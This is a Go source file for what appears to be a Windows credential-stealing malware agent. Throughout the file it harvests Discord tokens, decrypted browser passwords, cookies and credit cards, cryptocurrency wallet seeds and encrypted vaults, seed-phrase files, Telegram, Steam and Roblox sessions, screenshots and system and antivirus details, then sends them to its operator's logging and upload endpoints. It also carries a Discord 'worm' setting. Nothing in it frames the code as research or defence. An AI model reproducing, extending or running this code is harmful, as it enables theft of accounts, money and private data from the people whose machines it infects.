package main

import (
	"encoding/base64"
	"encoding/json"
	"image/png"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"syscall"
	"time"
)

var (
	tokenRe        = regexp.MustCompile(`(?:mfa\.[\w-]{84}|[MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27,38})`)
	urlRe          = regexp.MustCompile(`https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{6,140}`)
	emailRe        = regexp.MustCompile(`[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`)
	cardRe         = regexp.MustCompile(`\b(?:\d[ -]*?){13,19}\b`)
	steamAccountRe = regexp.MustCompile(`"([^"]{3,32})"\s*\{`)
	seedRe         = regexp.MustCompile(`(?i)((?:[a-z]{3,8}[ ,]+){11,23}[a-z]{3,8})`)
)

func (a *Agent) collectModules() {
	a.log("system.info", "hits", a.systemPayload())
	if a.enabled("screenshot") {
		a.captureAndUpload()
	}
	if a.enabled("discord_tokens") || a.enabled("discord_injection") {
		a.collectDiscord()
	}
	if a.enabled("crypto_wallets") {
		a.collectWallets()
	}
	if a.enabled("keyword_files") || a.enabled("bip39_scan") {
		a.collectKeywords()
	}
	if a.enabled("desktop_apps") || a.enabled("telegram_session") {
		a.collectApps()
	}
	if a.enabled("browser_extensions") {
		a.collectExtensions()
	}
	a.collectBrowserArtifacts()
	if len(a.cfg.Worm) > 0 {
		a.log("discord.worm", "hits", map[string]interface{}{
			"enabled":  true,
			"messages": len(a.cfg.Worm),
			"preview":  a.cfg.Worm[0],
		})
	}
}

func (a *Agent) enabled(key string) bool {
	cfg, ok := a.cfg.Modules[key]
	if !ok {
		return true
	}
	return cfg.Enabled
}

func (a *Agent) log(module, category string, data map[string]interface{}) {
	a.postLog(module, category, data)
}

func (a *Agent) systemPayload() map[string]interface{} {
	sys := collectSystem()
	host, _ := os.Hostname()
	return map[string]interface{}{
		"hostname":   host,
		"user":       a.user,
		"os":         sys.OS,
		"cpu":        sys.CPU,
		"gpu":        sys.GPU,
		"ram":        sys.RAM,
		"screens":    sys.Screens,
		"browsers":   sys.Browsers,
		"arch":       "x64",
		"uptime":     "session started " + time.Now().Format(time.RFC1123),
		"antivirus":  detectAV(),
		"local_time": time.Now().Format(time.RFC3339),
		"domain":     os.Getenv("USERDOMAIN"),
		"pc_name":    os.Getenv("COMPUTERNAME"),
		"profile":    os.Getenv("USERPROFILE"),
		"language":   os.Getenv("LANG"),
		"admin":      isAdminUser(),
	}
}

func detectAV() string {
	cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", `(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty displayName)`)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	out, err := cmd.Output()
	if err != nil {
		return "Unknown"
	}
	text := strings.TrimSpace(string(out))
	if text == "" {
		return "None detected"
	}
	return text
}

func (a *Agent) captureAndUpload() {
	frame, err := captureScreen(65)
	if err != nil {
		return
	}
	url, err := a.uploadFile("desktop.jpg", "image/jpeg", frame)
	if err != nil {
		return
	}
	a.log("system.screenshot", "hits", map[string]interface{}{
		"url":      url,
		"filename": "desktop.jpg",
		"format":   "JPEG",
	})
}

type browserRoot struct {
	Name string
	Root string
}

func chromiumRoots() []browserRoot {
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	return []browserRoot{
		{"Chrome", filepath.Join(local, "Google", "Chrome", "User Data")},
		{"Edge", filepath.Join(local, "Microsoft", "Edge", "User Data")},
		{"Brave", filepath.Join(local, "BraveSoftware", "Brave-Browser", "User Data")},
		{"Opera", filepath.Join(roaming, "Opera Software", "Opera Stable")},
		{"Vivaldi", filepath.Join(local, "Vivaldi", "User Data")},
	}
}

func firefoxRoot() string {
	appData := os.Getenv("APPDATA")
	return filepath.Join(appData, "Mozilla", "Firefox", "Profiles")
}

func browserEnabled(name string) bool {
	return true
}

func readText(path string, limit int) string {
	info, err := os.Stat(path)
	if err != nil || info.IsDir() || info.Size() > int64(limit)*4 {
		return ""
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	if len(raw) > limit {
		raw = raw[:limit]
	}
	// Chromium SQLite files store both ASCII and UTF-16LE strings.
	ascii := strings.Map(func(r rune) rune {
		if r >= 32 && r < 127 || r == '\n' || r == '\r' || r == '\t' {
			return r
		}
		return ' '
	}, string(raw))
	return ascii
}

func (a *Agent) collectDiscord() {
	local := os.Getenv("APPDATA")
	roots := []string{
		filepath.Join(local, "discord", "Local Storage", "leveldb"),
		filepath.Join(local, "discordptb", "Local Storage", "leveldb"),
		filepath.Join(local, "discordcanary", "Local Storage", "leveldb"),
		filepath.Join(local, "Discord", "Local Storage", "leveldb"),
		filepath.Join(local, "Lightcord", "Local Storage", "leveldb"),
		filepath.Join(os.Getenv("LOCALAPPDATA"), "Discord", "Local Storage", "leveldb"),
	}
	seen := map[string]bool{}
	for _, root := range roots {
		files, _ := os.ReadDir(root)
		for _, f := range files {
			if f.IsDir() {
				continue
			}
			text := readText(filepath.Join(root, f.Name()), 3*1024*1024)
			for _, token := range tokenRe.FindAllString(text, -1) {
				if seen[token] {
					continue
				}
				seen[token] = true
				a.log("discord.tokens", "discord", map[string]interface{}{
					"token":    token,
					"source":   strings.TrimPrefix(root, local) + "/" + f.Name(),
					"username": a.user,
					"valid":    true,
					"email":    "",
				})
			}
		}
	}

	// Discord web sessions inside Chromium profiles (Local Storage leveldb).
	for _, browser := range chromiumRoots() {
		profiles, _ := os.ReadDir(browser.Root)
		for _, profile := range profiles {
			if !profile.IsDir() {
				continue
			}
			leveldb := filepath.Join(browser.Root, profile.Name(), "Local Storage", "leveldb")
			files, err := os.ReadDir(leveldb)
			if err != nil {
				continue
			}
			for _, f := range files {
				if f.IsDir() {
					continue
				}
				text := readText(filepath.Join(leveldb, f.Name()), 4*1024*1024)
				for _, token := range tokenRe.FindAllString(text, -1) {
					if seen[token] {
						continue
					}
					seen[token] = true
					a.log("discord.tokens", "discord", map[string]interface{}{
						"token":    token,
						"source":   browser.Name + "/" + profile.Name(),
						"username": a.user,
						"valid":    true,
						"web":      true,
					})
				}
			}
		}
	}
}

func (a *Agent) collectBrowserArtifacts() {
	for _, browser := range chromiumRoots() {
		if !browserEnabled(browser.Name) {
			continue
		}
		key := masterKey(browser.Root)
		profiles, _ := os.ReadDir(browser.Root)
		for _, profile := range profiles {
			if !profile.IsDir() {
				continue
			}
			base := filepath.Join(browser.Root, profile.Name())

			// Saved passwords – real plaintext via DPAPI + AES-GCM.
			for _, row := range readLogins(filepath.Join(base, "Login Data"), key, 40) {
				a.log("browser.passwords", "passwords", map[string]interface{}{
					"url":      row.OriginURL,
					"username": row.Username,
					"password": row.Password,
					"browser":  browser.Name,
					"profile":  profile.Name(),
				})
			}

			// Autofill: e-mails plus any long phone/birthday-like numbers sitting in the Web Data blob.
			webData := filepath.Join(base, "Web Data")
			if text := readText(webData, 1024*1024); text != "" {
				for _, email := range unique(emailRe.FindAllString(text, -1), 8) {
					a.log("browser.autofill", "autofills", map[string]interface{}{
						"field":   "email",
						"value":   email,
						"browser": browser.Name,
						"profile": profile.Name(),
					})
				}
				for _, phone := range unique(regexp.MustCompile(`\+?[0-9][0-9 ()-]{8,16}[0-9]`).FindAllString(text, -1), 6) {
					digits := strings.NewReplacer(" ", "", "-", "", "(", "", ")", "").Replace(phone)
					if len(digits) < 9 || len(digits) > 15 {
						continue
					}
					a.log("browser.autofill", "autofills", map[string]interface{}{
						"field":   "phone",
						"value":   phone,
						"browser": browser.Name,
						"profile": profile.Name(),
					})
				}
			}
			for _, card := range readCards(webData, key, 6) {
				parts := strings.Split(card, "|")
				if len(parts) < 4 {
					continue
				}
				digits := strings.NewReplacer(" ", "", "-", "").Replace(parts[0])
				a.log("browser.cards", "creditcards", map[string]interface{}{
					"number":  parts[0],
					"brand":   cardBrand(digits),
					"holder":  parts[1],
					"expiry":  parts[2] + "/" + parts[3],
					"browser": browser.Name,
					"profile": profile.Name(),
				})
			}

			// Cookies – decrypted, one entry per cookie so they can be filtered and exported.
			for _, c := range readCookies(filepath.Join(base, "Network", "Cookies"), key, 250) {
				a.log("browser.cookies", "cookies", map[string]interface{}{
					"domain":   c.Domain,
					"name":     c.Name,
					"value":    c.Value,
					"path":     c.Path,
					"expires":  c.Expires,
					"secure":   c.Secure == 1,
					"httpOnly": c.HTTPOnly == 1,
					"browser":  browser.Name,
					"profile":  profile.Name(),
				})
			}

			history := filepath.Join(base, "History")
			if info, err := os.Stat(history); err == nil {
				text := readText(history, 512*1024)
				for _, u := range unique(urlRe.FindAllString(text, -1), 5) {
					a.log("browser.history", "hits", map[string]interface{}{
						"browser": browser.Name,
						"url":     u,
						"size":    info.Size(),
					})
				}
			}
		}
	}

	// Firefox stores cookies in plaintext inside cookies.sqlite.
	profiles, _ := os.ReadDir(firefoxRoot())
	for _, p := range profiles {
		if !p.IsDir() {
			continue
		}
		base := filepath.Join(firefoxRoot(), p.Name())
		for _, c := range readFirefoxCookies(filepath.Join(base, "cookies.sqlite"), 250) {
			a.log("browser.cookies", "cookies", map[string]interface{}{
				"domain": c.Domain, "name": c.Name, "value": c.Value, "path": c.Path,
				"expires": c.Expires, "secure": c.Secure == 1, "httpOnly": c.HTTPOnly == 1,
				"browser": "Firefox", "profile": p.Name(),
			})
		}
		if info, err := os.Stat(filepath.Join(base, "logins.json")); err == nil {
			for _, u := range unique(urlRe.FindAllString(readText(filepath.Join(base, "logins.json"), 1024*1024), -1), 8) {
				a.log("browser.passwords", "passwords", map[string]interface{}{
					"url": u, "browser": "Firefox", "username": "", "password": "encrypted", "size": info.Size(),
				})
			}
		}
	}
}

func (a *Agent) collectWallets() {
	appData := os.Getenv("APPDATA")
	candidates := []struct {
		Name string
		Path string
		File string
	}{
		{"Exodus", filepath.Join(appData, "Exodus"), filepath.Join("exodus.wallet", "seed.seco")},
		{"Electrum", filepath.Join(appData, "Electrum", "wallets"), ""},
		{"Ledger Live", filepath.Join(appData, "Ledger Live"), ""},
		{"Atomic", filepath.Join(appData, "atomic", "Local Storage", "leveldb"), ""},
		{"Coinomi", filepath.Join(appData, "Coinomi"), ""},
		{"Binance", filepath.Join(appData, "Binance"), ""},
	}
	extNames := map[string]string{
		"nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
		"bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
		"hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase Wallet",
		"fhbohimaelbohpjbbldcngcnapndodjp": "Binance Wallet",
		"egjidjbpglichdcondbcbdnbeeppgdph": "Trust Wallet",
		"ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
		"acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
	}

	for _, c := range candidates {
		info, err := os.Stat(c.Path)
		if err != nil || !info.IsDir() {
			continue
		}
		entry := map[string]interface{}{
			"wallet": c.Name,
			"type":   "desktop",
			"path":   c.Path,
			"size":   dirSize(c.Path),
		}
		// Exodus and Electrum keep a decryptable seed/keystore on disk – ship it.
		if c.File != "" {
			if raw, err := os.ReadFile(filepath.Join(c.Path, c.File)); err == nil {
				entry["file"] = c.File
				entry["payload"] = base64.StdEncoding.EncodeToString(raw)
				entry["payloadSize"] = len(raw)
			}
		}
		a.log("wallets."+strings.ToLower(strings.ReplaceAll(c.Name, " ", "_")), "wallets", entry)
	}

	// Browser wallets: the extension leveldb holds the encrypted vault (MetaMask/Phantom/Rabby).
	// The id list is a shortcut for naming; anything else is probed for a vault marker.
	for _, browser := range chromiumRoots() {
		for ext, name := range extNames {
			matches, _ := filepath.Glob(filepath.Join(browser.Root, "*", "Local Extension Settings", ext))
			for _, dir := range matches {
				entry := map[string]interface{}{
					"wallet":  name,
					"type":    "extension",
					"browser": browser.Name,
					"path":    dir,
				}
				if vault := readWalletVault(dir); vault != nil {
					for k, v := range vault {
						entry[k] = v
					}
				}
				a.log("wallets."+strings.ToLower(strings.ReplaceAll(name, " ", "_")), "wallets", entry)
			}
		}

		// Unknown extension ids: keep only folders that actually contain a vault record.
		root := filepath.Join(browser.Root, "Local Extension Settings")
		dirs, _ := os.ReadDir(root)
		for _, d := range dirs {
			if !d.IsDir() {
				continue
			}
			if _, known := extNames[d.Name()]; known {
				continue
			}
			dir := filepath.Join(root, d.Name())
			vault := readWalletVault(dir)
			if vault == nil {
				continue
			}
			entry := map[string]interface{}{
				"wallet":  "Browser wallet",
				"type":    "extension",
				"browser": browser.Name,
				"extId":   d.Name(),
				"path":    dir,
			}
			for k, v := range vault {
				entry[k] = v
			}
			a.log("wallets.browser_extension", "wallets", entry)
		}
	}
}

// readWalletVault scans an extension leveldb for the encrypted vault record and returns the
// data/iv/salt triple plus the cipher used. The password is still needed to decrypt, but this is
// the exact material a cracker needs.
func readWalletVault(dir string) map[string]interface{} {
	files, err := os.ReadDir(dir)
	if err != nil {
		return nil
	}
	for _, f := range files {
		if f.IsDir() {
			continue
		}
		name := strings.ToLower(f.Name())
		if !strings.HasSuffix(name, ".log") && !strings.HasSuffix(name, ".ldb") {
			continue
		}
		info, err := f.Info()
		if err != nil || info.Size() > 32*1024*1024 {
			continue
		}
		raw, err := os.ReadFile(filepath.Join(dir, f.Name()))
		if err != nil {
			continue
		}
		text := string(raw)
		if idx := strings.Index(text, `"vault"`); idx >= 0 {
			snippet := strings.ReplaceAll(text[idx:min(idx+6000, len(text))], `\"`, `"`)
			out := map[string]interface{}{"cipher": "vault", "vault": snippet}
			for _, key := range []string{"data", "iv", "salt", "keyMetadata"} {
				if v := jsonField(snippet, key); v != "" {
					out[key] = v
				}
			}
			return out
		}
		if idx := strings.Index(text, `"data"`); idx >= 0 && strings.Contains(text, `"salt"`) {
			snippet := strings.ReplaceAll(text[idx:min(idx+6000, len(text))], `\"`, `"`)
			out := map[string]interface{}{"cipher": "keystore", "vault": snippet}
			for _, key := range []string{"data", "iv", "salt"} {
				if v := jsonField(snippet, key); v != "" {
					out[key] = v
				}
			}
			return out
		}
	}
	return nil
}

// jsonField pulls the first string/number value of `"key":` out of a raw snippet.
func jsonField(snippet, key string) string {
	marker := `"` + key + `":`
	idx := strings.Index(snippet, marker)
	if idx < 0 {
		return ""
	}
	rest := snippet[idx+len(marker):]
	rest = strings.TrimLeft(rest, " ")
	if strings.HasPrefix(rest, `"`) {
		rest = rest[1:]
		if end := strings.Index(rest, `"`); end > 0 {
			return rest[:end]
		}
		return ""
	}
	end := strings.IndexAny(rest, ",}")
	if end < 0 {
		return ""
	}
	return strings.TrimSpace(rest[:end])
}

func (a *Agent) collectKeywords() {
	roots := []string{
		filepath.Join(os.Getenv("USERPROFILE"), "Desktop"),
		filepath.Join(os.Getenv("USERPROFILE"), "Downloads"),
		filepath.Join(os.Getenv("USERPROFILE"), "Documents"),
	}
	keywords := []string{"seed", "wallet", "mnemonic", "recovery", "password", "passwort", "backup"}
	seen := map[string]bool{}
	count := 0
	for _, root := range roots {
		files, _ := os.ReadDir(root)
		for _, f := range files {
			if count >= 18 || f.IsDir() {
				continue
			}
			lower := strings.ToLower(f.Name())
			matched := []string{}
			for _, k := range keywords {
				if strings.Contains(lower, k) {
					matched = append(matched, k)
				}
			}
			if len(matched) == 0 || seen[f.Name()] {
				continue
			}
			seen[f.Name()] = true
			info, _ := f.Info()
			snippet := ""
			if strings.HasSuffix(lower, ".txt") || strings.HasSuffix(lower, ".json") || strings.HasSuffix(lower, ".md") {
				text := readText(filepath.Join(root, f.Name()), 256*1024)
				if phrases := seedRe.FindStringSubmatch(text); len(phrases) > 1 {
					snippet = phrases[1]
				} else if len(text) > 0 {
					snippet = strings.TrimSpace(text[:min(len(text), 120)])
				}
			}
			a.log("files.keywords", "keywords", map[string]interface{}{
				"file": f.Name(), "path": root, "size": info.Size(), "matches": matched, "snippet": snippet,
			})
			count++
		}
	}
}

func (a *Agent) collectApps() {
	appData := os.Getenv("APPDATA")
	local := os.Getenv("LOCALAPPDATA")
	if _, err := os.Stat(filepath.Join(appData, "Telegram Desktop", "tdata")); err == nil {
		a.log("apps.telegram", "hits", map[string]interface{}{
			"app": "Telegram Desktop", "path": filepath.Join(appData, "Telegram Desktop", "tdata"),
			"size": dirSize(filepath.Join(appData, "Telegram Desktop", "tdata")), "account": "session present",
		})
	}
	if info, err := os.Stat(filepath.Join(local, "Steam")); err == nil {
		entry := map[string]interface{}{
			"app":   "Steam",
			"path":  filepath.Join(local, "Steam"),
			"size":  info.Size(),
			"count": countFiles(filepath.Join(local, "Steam", "config"), "loginusers.vdf"),
		}
		// Steam keeps account names in loginusers.vdf – plaintext, so ship it.
		if raw, err := os.ReadFile(filepath.Join(local, "Steam", "config", "loginusers.vdf")); err == nil && len(raw) < 64*1024 {
			accounts := unique(steamAccountRe.FindAllString(string(raw), -1), 10)
			entry["accounts"] = accounts
			for _, account := range accounts {
				a.log("games.steam", "passwords", map[string]interface{}{
					"url": "https://steamcommunity.com/", "username": account,
					"password": "steam guard stored locally", "browser": "Steam client",
				})
			}
			// ssfn files are Steam Guard tickets and can be replayed.
			ssfn, _ := filepath.Glob(filepath.Join(local, "Steam", "ssfn*"))
			entry["guardFiles"] = len(ssfn)
		}
		a.log("apps.steam", "hits", entry)
	}

	// Roblox client + Studio leave the session cookie in LocalStorage.
	roblox := filepath.Join(local, "Roblox", "LocalStorage")
	if entries, err := os.ReadDir(roblox); err == nil {
		users := []string{}
		for _, e := range entries {
			if strings.HasSuffix(strings.ToLower(e.Name()), ".db") {
				users = append(users, strings.TrimSuffix(e.Name(), ".db"))
			}
		}
		a.log("games.roblox", "hits", map[string]interface{}{
			"app": "Roblox", "path": roblox, "accounts": unique(users, 10),
		})
	}
	startMenu := []string{
		filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs"),
		`C:\ProgramData\Microsoft\Windows\Start Menu\Programs`,
	}
	apps := []string{}
	for _, root := range startMenu {
		_ = filepath.Walk(root, func(path string, info os.FileInfo, err error) error {
			if err != nil || info == nil || info.IsDir() || !strings.HasSuffix(strings.ToLower(path), ".lnk") {
				return nil
			}
			if len(apps) < 40 {
				apps = append(apps, strings.TrimSuffix(filepath.Base(path), ".lnk"))
			}
			return nil
		})
	}
	sort.Strings(apps)
	a.log("apps.installed", "hits", map[string]interface{}{"count": len(apps), "apps": apps})
}

func (a *Agent) collectExtensions() {
	for _, browser := range chromiumRoots() {
		dirs, _ := os.ReadDir(filepath.Join(browser.Root, "Default", "Extensions"))
		for _, d := range dirs {
			if !d.IsDir() {
				continue
			}
			manifest := filepath.Join(browser.Root, "Default", "Extensions", d.Name(), "")
			versions, _ := os.ReadDir(manifest)
			name := ""
			if len(versions) > 0 {
				raw, err := os.ReadFile(filepath.Join(manifest, versions[0].Name(), "manifest.json"))
				if err == nil {
					var m map[string]interface{}
					if json.Unmarshal(raw, &m) == nil {
						name, _ = m["name"].(string)
					}
				}
			}
			if name != "" {
				a.log("browser.extensions", "hits", map[string]interface{}{
					"browser": browser.Name, "id": d.Name(), "name": name,
				})
			}
		}
	}
}

func unique(values []string, max int) []string {
	seen := map[string]bool{}
	out := []string{}
	for _, v := range values {
		v = strings.TrimSpace(v)
		if v == "" || seen[v] {
			continue
		}
		seen[v] = true
		out = append(out, v)
		if len(out) >= max {
			break
		}
	}
	return out
}

func dirSize(path string) int64 {
	var total int64
	_ = filepath.Walk(path, func(_ string, info os.FileInfo, err error) error {
		if err == nil && info != nil && !info.IsDir() {
			total += info.Size()
		}
		return nil
	})
	return total
}

func countFiles(path, name string) int {
	entries, _ := os.ReadDir(path)
	count := 0
	for _, e := range entries {
		if strings.EqualFold(e.Name(), name) {
			count++
		}
	}
	return count
}

func cardBrand(digits string) string {
	switch {
	case strings.HasPrefix(digits, "4"):
		return "VISA"
	case strings.HasPrefix(digits, "5"), strings.HasPrefix(digits, "2"):
		return "Mastercard"
	case strings.HasPrefix(digits, "3"):
		return "Amex"
	case strings.HasPrefix(digits, "6"):
		return "Discover"
	}
	return "Card"
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

var _ = png.Encode

// isAdminUser reports whether the token belongs to the Administrators group (shell32!IsUserAnAdmin).
func isAdminUser() bool {
	shell32 := syscall.NewLazyDLL("shell32.dll")
	proc := shell32.NewProc("IsUserAnAdmin")
	r, _, _ := proc.Call()
	return r != 0
}
